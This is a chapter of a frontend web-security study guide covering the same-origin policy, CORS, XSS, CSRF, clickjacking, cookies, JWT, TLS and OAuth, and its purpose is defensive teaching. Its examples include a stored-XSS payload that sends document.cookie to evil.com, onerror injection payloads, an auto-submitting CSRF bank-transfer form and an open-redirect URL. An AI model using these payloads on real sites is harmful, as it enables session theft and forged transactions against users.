# 2. Security

> **Level:** beginner → advanced
> **You'll be able to:** state exactly what the same-origin policy does and does
> not block, debug a CORS failure without guessing, and give the real defence for
> XSS, CSRF, and clickjacking rather than the folklore one.

---

## 2.1 The wrong model

Three beliefs that are each half-true and therefore dangerous:

> **"The same-origin policy stops other sites making requests to my server."**
> It does not. It stops them **reading the response**. The request is sent, and
> any side effects it causes have already happened. That gap *is* CSRF.

> **"CORS is a security feature that protects my API."**
> CORS **relaxes** the same-origin policy. It is a mechanism for a server to opt
> *into* being read cross-origin. It protects the *user's browser*, not your
> server — `curl` ignores it entirely, and so does any non-browser client.

> **"I escape user input on the way in, so I'm safe from XSS."**
> Escaping depends on where the value ends up. The correct escaping for HTML text
> is wrong for an attribute, wrong for a URL, and wrong inside a `<script>`.
> Escaping happens **on output, in context** — never once, on input.

The real model in one line: **the browser's security model is built on origins,
and every mechanism below is either enforcing that boundary, deliberately
relaxing it, or patching a case where the boundary does not help.**

---

## 2.2 The same-origin policy

An **origin** is the triple `scheme + host + port`. All three must match exactly.

| URL compared to `https://example.com/app` | Same origin? | Why |
| --- | --- | --- |
| `https://example.com/other` | **yes** | path is irrelevant |
| `http://example.com/app` | no | different scheme |
| `https://api.example.com/app` | no | different host — subdomains count |
| `https://example.com:8443/app` | no | different port |
| `https://example.com:443/app` | **yes** | 443 is the default for https |

### What the SOP blocks

- Reading the response body of a cross-origin `fetch`/`XHR` (without CORS).
- Reading a cross-origin iframe's DOM, or `contentWindow.document`.
- Reading pixels from a canvas tainted by a cross-origin image.
- Reading cross-origin `localStorage`, `sessionStorage`, `IndexedDB`, cookies.

### What the SOP does **not** block

This list is the interesting half, and it is where the vulnerabilities live:

- **Sending** a cross-origin request. It goes out; the browser just refuses to
  hand you the reply. → **CSRF**
- Embedding cross-origin resources: `<img src>`, `<script src>`, `<link rel=stylesheet>`,
  `<iframe src>`, `<video>`, fonts, form submissions to any URL.
- `postMessage` between windows (which is the sanctioned escape hatch — and you
  **must** check `event.origin` on receipt).
- Reading the *dimensions* of a loaded cross-origin image, or the *fact* that it
  loaded — a side channel.
- Top-level navigation to any origin.

Note that `<script src="https://other.com/x.js">` executes **in your origin** with
full access to your DOM and cookies. That is the entire supply-chain risk in one
sentence, and the reason for Subresource Integrity (§2.12).

### Relaxations

- `document.domain` — historical, now deprecated and disabled by default.
- **CORS** — the server opts in per-request. §2.3.
- `postMessage` + `MessageChannel` — explicit, message-passing.
- `Cross-Origin-Resource-Policy`, `Cross-Origin-Embedder-Policy`, and
  `Cross-Origin-Opener-Policy` — the newer headers that *tighten* things, required
  for `SharedArrayBuffer` and precise timers after Spectre.

> **Read:** [MDN — Same-origin policy](https://developer.mozilla.org/en-US/docs/Web/Security/Same-origin_policy) ·
> BFE questions [#34](https://bigfrontend.dev/question/34) · [#115](https://bigfrontend.dev/question/115)

---

## 2.3 CORS, in full

### Simple requests

A request is "simple" (no preflight) only if **all** of these hold:

- method is `GET`, `HEAD`, or `POST`;
- the only headers set by the author are on the CORS-safelist:
  `Accept`, `Accept-Language`, `Content-Language`, `Content-Type`, `Range`;
- `Content-Type` is one of `text/plain`, `multipart/form-data`,
  `application/x-www-form-urlencoded` — **`application/json` is not on the list**,
  which is why almost every real API call is preflighted;
- no `ReadableStream` body, no listener on `XMLHttpRequestUpload`.

```
 SIMPLE REQUEST                              (no extra round trip)

  browser (https://app.com)                  server (https://api.com)
     │                                            │
     │ ── GET /data ─────────────────────────────▶│
     │    Origin: https://app.com                 │
     │                                            │
     │ ◀───────────────────────── 200 OK ─────────│
     │    Access-Control-Allow-Origin: https://app.com
     │                                            │
     │ browser checks the header:                 │
     │   match  → hand the body to JS             │
     │   absent → the request SUCCEEDED, but JS   │
     │            gets a TypeError and an empty   │
     │            opaque response                 │
```

**The request reached the server and its side effects happened even when CORS
"blocks" it.** That is the sentence that separates people who understand CORS
from people who have only fought it.

### Preflighted requests

Anything not simple gets an `OPTIONS` probe first:

```
 PREFLIGHTED REQUEST                          (one extra round trip)

  browser                                    server
     │ ── OPTIONS /data ─────────────────────────▶│   ← the preflight
     │    Origin: https://app.com                 │
     │    Access-Control-Request-Method: PUT      │
     │    Access-Control-Request-Headers: content-type, x-token
     │                                            │
     │ ◀───────────────────── 204 No Content ─────│
     │    Access-Control-Allow-Origin: https://app.com
     │    Access-Control-Allow-Methods: GET, PUT, DELETE
     │    Access-Control-Allow-Headers: content-type, x-token
     │    Access-Control-Max-Age: 86400           │   ← cache the preflight 24h
     │                                            │
     │  ✓ approved — now send the real request    │
     │ ── PUT /data ─────────────────────────────▶│
     │    Origin: https://app.com                 │
     │    Content-Type: application/json          │
     │    X-Token: …                              │
     │ ◀───────────────────────── 200 OK ─────────│
     │    Access-Control-Allow-Origin: https://app.com
```

If the preflight fails, **the real request is never sent**. That is the one case
where CORS genuinely prevents a side effect.

### The headers

| Response header | Purpose |
| --- | --- |
| `Access-Control-Allow-Origin` | `*` or a **single** origin. Never a list, never a wildcard subdomain pattern |
| `Access-Control-Allow-Methods` | preflight only |
| `Access-Control-Allow-Headers` | preflight only; must list every non-safelisted request header |
| `Access-Control-Allow-Credentials: true` | permit cookies / `Authorization` / TLS client certs |
| `Access-Control-Expose-Headers` | which **response** headers JS may read — by default only the safelisted six |
| `Access-Control-Max-Age` | how long to cache the preflight |

`Access-Control-Expose-Headers` is the quiet one: without it, `response.headers.get('X-Total-Count')`
returns `null` even though the header is visibly on the wire in DevTools. That
confuses people for hours.

### Credentials mode, and why `*` is forbidden with it

```js
fetch(url, { credentials: 'omit' })        // never send cookies
fetch(url, { credentials: 'same-origin' }) // default — cookies only same-origin
fetch(url, { credentials: 'include' })     // send cookies cross-origin
```

With `credentials: 'include'`, the server **must** reply with:

- `Access-Control-Allow-Origin: <the exact origin>` — a literal `*` is rejected;
- `Access-Control-Allow-Credentials: true`.

The reason is not arbitrary. `*` means "any site may read this". Combined with
cookies, that would mean *any site on the internet could make an authenticated
request as the logged-in user and read the result* — every API becomes readable by
every attacker. Forbidding the combination forces the server to name the origins
it trusts.

Which leads to the implementation trap:

```js
// ✗ the vulnerability that ships constantly
res.setHeader('Access-Control-Allow-Origin', req.headers.origin)  // reflects ANY origin
res.setHeader('Access-Control-Allow-Credentials', 'true')
// This is equivalent to `*` with credentials. Any site can now read authenticated
// responses.

// ✓ allowlist
const ALLOWED = new Set(['https://app.example.com', 'https://admin.example.com'])
if (ALLOWED.has(req.headers.origin)) {
  res.setHeader('Access-Control-Allow-Origin', req.headers.origin)
  res.setHeader('Vary', 'Origin')        // ← or a CDN caches one origin's header for all
  res.setHeader('Access-Control-Allow-Credentials', 'true')
}
```

`Vary: Origin` is mandatory whenever the ACAO header is computed from the request.
Omitting it is a cache-poisoning bug.

### Debugging CORS, in order

1. Is the failure on the **preflight** or the **actual** request? The Network tab
   shows the `OPTIONS` separately.
2. Does the server return a **2xx** for `OPTIONS`? Many frameworks 404 or 405 it
   because no route is registered for that method.
3. Is the failing header listed in `Access-Control-Allow-Headers`? Compare against
   `Access-Control-Request-Headers` character by character.
4. Are you using `credentials: 'include'` with a wildcard ACAO?
5. Is a **redirect** involved? A redirect during a preflight is not allowed.
6. Is the error actually a network/DNS/TLS failure? Those also surface as CORS
   errors in the console because the browser cannot read the (nonexistent)
   response.

And the answer that solves it in practice: **put the API behind the same origin
via a reverse proxy** (`/api/*` → the backend). No CORS, no preflight round trip,
no credential complications. Say this — it shows you know CORS is a workaround, not
an architecture.

> **Read:** [MDN — CORS](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CORS) ·
> BFE questions [#36](https://bigfrontend.dev/question/36) · [#117](https://bigfrontend.dev/question/117)

---

## 2.4 XSS

**Cross-Site Scripting: attacker-controlled data is interpreted as code in the
victim's origin.** Once that happens the attacker has everything — cookies,
`localStorage`, the DOM, the ability to make authenticated requests. XSS is the
single highest-impact frontend vulnerability.

### The three kinds

**Stored (persistent).** The payload is saved server-side and served to every
visitor. Worst impact — one comment can hit every user.

```
 attacker posts a comment:  Nice post<script>fetch('//evil.com?c='+document.cookie)</script>
 server stores it verbatim → every reader executes it
```

**Reflected.** The payload is in the request and echoed back in the response. The
attacker must get the victim to click a crafted link.

```
 https://site.com/search?q=<img src=x onerror=alert(1)>
 → the page renders: "No results for <img src=x onerror=alert(1)>"
```

**DOM-based.** No server involvement at all — client-side JS reads attacker-
controlled input and writes it into a dangerous sink.

```js
// the classic
document.getElementById('out').innerHTML = location.hash.slice(1)
// https://site.com/#<img src=x onerror=alert(document.cookie)>
```

Sources: `location.*`, `document.referrer`, `window.name`, `postMessage` data,
`localStorage`. Sinks: `innerHTML`, `outerHTML`, `insertAdjacentHTML`,
`document.write`, `eval`, `new Function`, `setTimeout(string)`, `element.src`
on a `<script>`, `href="javascript:"`, and framework escape hatches
(`dangerouslySetInnerHTML`, `v-html`, `[innerHTML]`, `{@html}`).

### The defences, in order of value

**1. Do not build HTML from strings.** `textContent` is immune by construction:

```js
el.textContent = untrusted           // ✓ always safe
el.innerHTML   = untrusted           // ✗ never
el.setAttribute('href', untrusted)   // ✗ still unsafe — javascript: URLs
```

**2. Contextual escaping.** The correct encoding depends entirely on where the
value lands:

| Context | Escape | Example danger |
| --- | --- | --- |
| HTML text | `& < > " '` → entities | `<script>` |
| HTML attribute (quoted) | the same, and **always quote** | `x onerror=…` when unquoted |
| URL / query param | `encodeURIComponent` | `javascript:` scheme, `&` injection |
| Inside `<script>` | JSON-encode, then escape `<`, `/` | `</script>` closes the block |
| CSS value | strict allowlist | `url(javascript:…)`, `expression()` |

**Validate URL schemes explicitly** — escaping does nothing against
`javascript:alert(1)` in an `href`:

```js
const url = new URL(untrusted, location.origin)
if (!['http:', 'https:', 'mailto:'].includes(url.protocol)) throw new Error('bad scheme')
```

**3. Content Security Policy** — defence in depth that turns an XSS bug into a
non-event:

```
 Content-Security-Policy:
   default-src 'self';
   script-src 'self' 'nonce-r4nd0m' 'strict-dynamic';
   object-src 'none';
   base-uri 'none';
   frame-ancestors 'none';
   report-uri /csp-report
```

- A **nonce** (or hash) per response means injected inline scripts do not run,
  because the attacker cannot guess the nonce.
- `'strict-dynamic'` lets your trusted scripts load their own dependencies without
  maintaining a host allowlist (host allowlists are routinely bypassable via JSONP
  endpoints on allowlisted CDNs).
- `object-src 'none'` and `base-uri 'none'` close two well-known bypasses.
- **`'unsafe-inline'` defeats the entire policy.** If you must ship it, you do not
  have a CSP.
- Deploy with `Content-Security-Policy-Report-Only` first and watch the reports.

**4. Trusted Types** — the strongest available, currently Chromium-only. It makes
dangerous sinks reject plain strings at the DOM level:

```
 Content-Security-Policy: require-trusted-types-for 'script'; trusted-types default
```

```js
const policy = trustedTypes.createPolicy('default', {
  createHTML: (s) => DOMPurify.sanitize(s),
})
el.innerHTML = policy.createHTML(untrusted)   // a raw string now throws
```

This converts XSS from "audit every line forever" into "audit the policy
functions" — a genuinely different class of guarantee.

**5. Sanitise when you must render rich HTML.** Use a maintained,
allowlist-based library (DOMPurify). Never write your own; never use a blacklist.
The forthcoming native `Element.setHTML()` / Sanitizer API is the standard version.

**6. `HttpOnly` cookies** limit the blast radius: XSS can still *act* as the user
via `fetch`, but cannot exfiltrate the session token itself.

> **Read:** [OWASP — XSS Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html) ·
> [MDN — CSP](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP) ·
> BFE questions [#123](https://bigfrontend.dev/question/123) · [#132](https://bigfrontend.dev/question/132)

---

## 2.5 CSRF

**Cross-Site Request Forgery: the attacker makes the victim's browser send an
authenticated request the victim did not intend.** It exploits the fact that
cookies are attached *automatically*, by origin of the destination, regardless of
who initiated the request.

```
 1. Victim logs into bank.com → browser stores  Cookie: session=abc
 2. Victim (still logged in) visits evil.com
 3. evil.com serves:

      <form action="https://bank.com/transfer" method="POST" id="f">
        <input name="to" value="attacker">
        <input name="amount" value="10000">
      </form>
      <script>f.submit()</script>

 4. The browser sends the POST to bank.com WITH the session cookie attached.
 5. bank.com sees a valid session and performs the transfer.

 The attacker never reads the response — SOP still blocks that.
 They did not need to. The side effect already happened.
```

Note that a plain form POST is a **simple request**: no preflight, no CORS
involvement, nothing to block it.

### The defences

**1. `SameSite` cookies — the modern primary defence.**

| Value | Sent on cross-site requests? |
| --- | --- |
| `Strict` | never — even when following a link from another site (which logs the user out visually on arrival) |
| `Lax` | only on **top-level GET navigations**. Not on POST, not on iframes, not on `fetch`, not on `<img>` |
| `None` | always — **requires `Secure`** |

`Lax` is the browser default now and it kills the classic form-POST attack
outright. Use `Strict` for genuinely sensitive actions; use `None; Secure` only
for deliberate cross-site embedding, and then you need the other defences.

**2. CSRF tokens (synchroniser token pattern).** The server issues a random,
per-session (or per-request) token, embeds it in the form or exposes it to JS, and
requires it back in a header or body field. The attacker cannot read it — SOP
prevents that — so they cannot forge the request.

The **double-submit cookie** variant is stateless: send the token both as a cookie
and as a header, and require them to match. Weaker (a subdomain XSS or a cookie-
setting bug breaks it), but it needs no server-side storage.

**3. Check `Origin` / `Referer`.** For any state-changing request, verify the
`Origin` header is one of yours. `Origin` is set by the browser on all POSTs and
cannot be forged by page JS. Cheap and effective as a second layer.

**4. Never use GET for state changes.** A `<img src="/delete?id=5">` on any page in
the world will fire it. This is also just correct HTTP semantics (§1.4).

**5. Custom headers.** Requiring e.g. `X-Requested-With` forces a preflight, which
a cross-site form cannot produce. Only works for JSON APIs, and only if you do not
reflect arbitrary origins in CORS.

**CSRF vs XSS, said crisply:** *XSS is the attacker running code in your origin.
CSRF is the attacker using the victim's credentials from a different origin
without reading anything. XSS defeats every CSRF defence, so fix XSS first.*

> **Read:** [OWASP — CSRF Prevention](https://cheatsheetseries.owasp.org/cheatsheets/Cross-Site_Request_Forgery_Prevention_Cheat_Sheet.html) ·
> BFE question [#135](https://bigfrontend.dev/question/135)

---

## 2.6 Clickjacking, and open redirects

### Clickjacking

The attacker loads your site in a transparent iframe over their own page, so the
victim thinks they are clicking "Play video" and are actually clicking "Delete
account" or "Authorise payment".

```
   what the victim sees             what is actually on top
 ┌──────────────────────┐         ┌──────────────────────┐
 │                      │         │  [ Authorise £500 ]  │  ← your site, opacity 0
 │   ▶  PLAY VIDEO      │    +    │                      │     positioned so the
 │                      │         │                      │     button lands under
 └──────────────────────┘         └──────────────────────┘     the fake one
```

Defences, in order:

```
 Content-Security-Policy: frame-ancestors 'none'          ← the modern answer
 Content-Security-Policy: frame-ancestors 'self' https://partner.com
 X-Frame-Options: DENY                                    ← legacy, keep for old browsers
```

`frame-ancestors` supersedes `X-Frame-Options`, supports multiple origins, and is
honoured over it where both are present. The old JS "frame-busting" scripts
(`if (top !== self) top.location = self.location`) are bypassable and should not be
relied on.

### Open redirect

```
 https://yoursite.com/login?next=https://evil.com
 → after login, you redirect the user to evil.com, from your own trusted domain
```

Impact: phishing with your domain's credibility, and — worse — stolen OAuth codes
and tokens when the redirect target is used in an auth flow. The fix is never to
redirect to a user-supplied absolute URL:

```js
// ✓ allowlist, or accept only same-origin relative paths
const next = params.get('next') ?? '/'
const safe = next.startsWith('/') && !next.startsWith('//') ? next : '/'
```

The `//evil.com` case is the one people miss — it is a protocol-relative *absolute*
URL that looks like a path.

---

## 2.7 Cookie security attributes

```
 Set-Cookie: session=abc123; HttpOnly; Secure; SameSite=Lax; Path=/; Max-Age=3600;
             Domain=example.com
```

| Attribute | Effect | Protects against |
| --- | --- | --- |
| `HttpOnly` | invisible to `document.cookie` | **XSS exfiltration of the session** |
| `Secure` | HTTPS only | network sniffing, downgrade |
| `SameSite=Lax\|Strict` | not sent on cross-site requests | **CSRF** |
| `Path=/admin` | scoped by path | mild isolation (not a security boundary) |
| `Domain=example.com` | shared with **all** subdomains | this *widens* scope — omit it unless you need it |
| `Max-Age` / `Expires` | lifetime; omit both for a session cookie | stale credentials |
| `__Host-` prefix | browser enforces `Secure`, `Path=/`, and **no `Domain`** | subdomain cookie-injection attacks |

Two non-obvious points worth having ready:

- **Cookies ignore ports and (largely) schemes.** They are scoped by *site*, not
  origin. `http://example.com:3000` and `https://example.com` share cookies. This
  is a rare place where the web's security boundary is not the origin.
- **`__Host-` is free hardening.** `Set-Cookie: __Host-session=…; Secure; Path=/`
  cannot be set or overwritten by a subdomain, which closes a whole class of
  session-fixation attack.

---

## 2.8 JWT

### Structure

```
 eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9 . eyJzdWIiOiIxMjMiLCJleHAiOjE3MDB9 . dBjftJeZ4CVP…
 └──────────── header ───────────────┘ └──────────── payload ──────────┘ └── signature ─┘
        base64url                            base64url                      base64url

 header  { "alg": "HS256", "typ": "JWT" }
 payload { "sub": "123", "name": "Ada", "iat": …, "exp": …, "iss": …, "aud": … }
 signature = HMAC-SHA256(base64url(header) + "." + base64url(payload), secret)
```

**Base64url is encoding, not encryption.** Anyone holding the token can read the
payload. Never put anything secret in it. The signature guarantees *integrity and
authenticity* — that the token was issued by someone with the key and has not been
altered — nothing more.

`HS256` is symmetric (one shared secret; anyone who can verify can also forge).
`RS256`/`ES256` are asymmetric (the issuer signs with a private key, everyone
verifies with the public key) — the right choice when multiple services verify
tokens.

Verification rules, all mandatory: check the signature; **pin the expected
algorithm** rather than trusting the header's `alg` (the `alg: none` attack, and
the HS/RS confusion attack where an attacker signs with the public key as an HMAC
secret); check `exp`, `nbf`, `iss`, and `aud`.

### Where to store it

| Storage | XSS-safe | CSRF-safe | Notes |
| --- | :---: | :---: | --- |
| `localStorage` | **no** | yes | readable by any script in your origin; survives tab close |
| `sessionStorage` | **no** | yes | same, per-tab |
| JS-readable cookie | **no** | no | worst of both |
| **`HttpOnly` + `Secure` + `SameSite` cookie** | **yes** | yes (with SameSite) | the recommended default |
| In-memory (a JS variable) | mostly | yes | lost on reload — pair with a refresh-token cookie |

**Why `localStorage` is contentious.** The pro-`localStorage` argument: XSS is
game over regardless, since an attacker with script execution can simply make
authenticated requests from the victim's browser. The counter-argument, which is
stronger: an `HttpOnly` cookie means the attacker cannot *steal the token itself*
and replay it later from their own machine — the attack is confined to the
victim's live session in their browser. Reducing the blast radius is worth
something, and "XSS is game over anyway" is not a reason to hand the attacker a
portable credential.

**The practical answer to give:** refresh token in an `HttpOnly; Secure;
SameSite=Strict` cookie scoped to the refresh endpoint; access token short-lived
(5–15 minutes) and held **in memory**; renew silently on 401. This survives XSS
reasonably well, survives CSRF via `SameSite`, and survives a page reload via the
refresh call.

### Sessions vs JWTs

| | Server session | JWT |
| --- | --- | --- |
| State | server-side store | stateless, self-contained |
| Revocation | **immediate** — delete the row | **hard** — valid until `exp` unless you add a denylist (which reintroduces state) |
| Horizontal scaling | needs shared storage | none needed |
| Size on the wire | a small id | the whole payload, on every request |
| Best for | classic web apps | service-to-service, short-lived access tokens |

Revocation is the honest weakness. If someone asks "how do you log a JWT user out
everywhere immediately", the answer is: short expiry plus a refresh token you *can*
revoke, or a token-version claim checked against a fast store — and yes, that
means it is no longer purely stateless.

> **Read:** [MDN — JSON Web Token (glossary)](https://developer.mozilla.org/en-US/docs/Glossary/JWT) ·
> [RFC 7519 — JSON Web Token](https://www.rfc-editor.org/rfc/rfc7519) ·
> [RFC 8725 — JWT Best Current Practices](https://www.rfc-editor.org/rfc/rfc8725) ·
> BFE questions [#145](https://bigfrontend.dev/question/145) · [#147](https://bigfrontend.dev/question/147)

---

## 2.9 Symmetric vs asymmetric encryption

| | Symmetric | Asymmetric |
| --- | --- | --- |
| Keys | one shared secret | a public/private key pair |
| Speed | **fast** (AES is hardware-accelerated) | ~1000× slower |
| Key distribution | **the hard problem** — how do both sides get it? | trivial — publish the public key |
| Algorithms | AES-GCM, ChaCha20-Poly1305 | RSA, ECDSA, Ed25519, ECDH |
| Used in TLS for | the actual data | the handshake: key agreement + certificate signatures |

The reason TLS uses both is exactly this trade: asymmetric crypto solves key
distribution but is too slow for bulk data, so the handshake uses it once to agree
a **symmetric session key**, and everything after is symmetric. That is the whole
design in one sentence, and it is a common interview question.

**Hashing is neither.** A hash (SHA-256) is one-way and keyless — it verifies
integrity, it does not encrypt. Passwords need a *slow*, salted password hash
(bcrypt, scrypt, Argon2), never SHA-256, precisely because speed is the attacker's
advantage.

---

## 2.10 HTTPS end to end

```
 1. Server has a certificate: { domain, public key, issuer, validity } signed by a CA
 2. Client connects; server presents the cert chain
 3. Client validates:
      a. does the chain lead to a root in the OS/browser trust store?
      b. does the CN/SAN match the hostname it asked for?
      c. is it within its validity dates?
      d. is it revoked?  (OCSP stapling / CRLite)
 4. Key exchange (ECDHE) → both sides derive the same symmetric session key,
    without it ever crossing the wire
 5. All application data is encrypted+authenticated with that key
 6. Forward secrecy: the session key is ephemeral, so stealing the server's private
    key later does not decrypt recorded past traffic
```

What HTTPS gives you, in three words each: **confidentiality** (nobody on the path
reads it), **integrity** (nobody alters it undetected), **authentication** (you are
talking to the domain you asked for). What it does **not** give you: any guarantee
that the site is honest, safe, or well-run. A padlock means encrypted, not
trustworthy — phishing sites have valid certificates.

Related headers: `Strict-Transport-Security: max-age=63072000; includeSubDomains;
preload` forces HTTPS for the whole domain for two years and can be preloaded into
browsers, closing the initial-plaintext-request window. And note that HTTPS is a
prerequisite for service workers, `SharedArrayBuffer`, geolocation, the camera,
HTTP/2, and most modern APIs — it is table stakes.

---

## 2.11 SSO and OAuth, conceptually

**Distinguish the two up front** — it is the most common follow-up:

- **OAuth 2.0 is authorisation**: "let this app access my Google Drive files."
- **OpenID Connect (OIDC)** is a thin identity layer on top of OAuth 2.0 that adds
  an `id_token` (a JWT about *who the user is*). **That** is authentication.
- **SAML** is the older XML-based enterprise SSO protocol, still ubiquitous in
  corporate identity providers.

The flow you should be able to draw — Authorization Code with PKCE, which is now
the recommended flow for **both** SPAs and server apps:

```
 User        Browser/App                Your server        Identity Provider
  │  click login  │                          │                      │
  │──────────────▶│  generate code_verifier, │                      │
  │               │  code_challenge = S256(v)│                      │
  │               │─── redirect to IdP ─────────────────────────────▶│
  │               │    ?client_id&redirect_uri&scope&state           │
  │               │    &code_challenge&code_challenge_method=S256    │
  │◀── login + consent at the IdP ───────────────────────────────────│
  │               │◀── redirect back with ?code=…&state=… ───────────│
  │               │  verify `state` matches (CSRF defence)           │
  │               │── POST code + code_verifier ──▶│                 │
  │               │                                │─ exchange ─────▶│
  │               │                                │◀ access_token,  │
  │               │                                │  id_token,      │
  │               │                                │  refresh_token  │
  │               │◀── set HttpOnly session cookie ┤                 │
```

The four security details that matter, and why:

- **`state`** is a CSRF token for the redirect — without it an attacker can graft
  their own authorisation code onto your session.
- **PKCE** (`code_verifier` / `code_challenge`) stops an intercepted authorisation
  code being redeemed by anyone who did not originate the request. It replaced the
  implicit flow, which returned tokens in the URL fragment and is now discouraged.
- **`redirect_uri` must be exactly registered**, not pattern-matched — this is
  where open redirects (§2.6) turn into full account takeover.
- **Tokens should end up in an `HttpOnly` cookie** set by your own backend (the
  "backend-for-frontend" pattern), not in `localStorage`.

---

## 2.12 Dependency and supply-chain hygiene

Your `node_modules` is executable code from strangers, running with full
privileges at build time and shipping into your users' browsers. Recent history
(event-stream, ua-parser-js, node-ipc, the xz backdoor) says this is not
theoretical.

| Practice | Why |
| --- | --- |
| **Lockfiles committed**, `npm ci` in CI | reproducible installs; a lockfile is the only thing pinning transitive versions |
| `npm audit` / Dependabot / Snyk in CI | known CVEs, automatically |
| `--ignore-scripts` where feasible | `postinstall` scripts are the primary attack vector |
| Pin exact versions for critical deps | `^` lets a compromised patch release in automatically (§ module 3) |
| Review the dependency **tree**, not the list | 12 direct deps routinely means 1,200 transitive ones |
| Minimise dependencies | the best defence: is this a one-line function? |
| **Subresource Integrity** on any CDN `<script>` | `<script src="…" integrity="sha384-…" crossorigin>` — the file must hash to exactly this, or it does not run |
| Vendor or self-host third-party scripts | a third-party script tag is a standing offer of full XSS |
| CSP with `strict-dynamic` and no host allowlist | limits what an injected script can do |
| Verify provenance (npm provenance, sigstore) | ties a published package to the source commit and CI run that built it |

The organisational point worth making in an interview: **treat a dependency update
like a code change** — it should go through CI, a canary, and a rollback plan, not
be applied by a bot straight to production.

---

## 2.13 Prove it yourself

Two minutes each, out loud, no notes.

1. A cross-origin `fetch` "fails with CORS". Did the request reach the server? Did
   its side effects happen? What exactly did the browser refuse to do?
2. Why can `Access-Control-Allow-Origin: *` not be combined with
   `credentials: 'include'`? Construct the attack that rule prevents.
3. Give the three kinds of XSS with a one-line example each, then give the four
   defences in order of value.
4. Draw the CSRF attack. Then explain why `SameSite=Lax` breaks it, and name one
   case `Lax` does not cover.
5. Where would you store a JWT, and defend the choice against someone who says
   "XSS is game over anyway".
6. Why does TLS use both symmetric and asymmetric cryptography?
7. What does `state` do in an OAuth authorisation-code flow, and what does PKCE
   add on top?
8. A colleague adds `<script src="https://cdn.example.com/lib.js">` to the app.
   Name three things you would require before approving it.

---

## Next

[3. Tooling, Performance, and Patterns](./03-tooling-performance-and-patterns.md)
— modules, bundlers, semver, metrics, workers, rendering strategies, and the
design patterns that get asked by name.
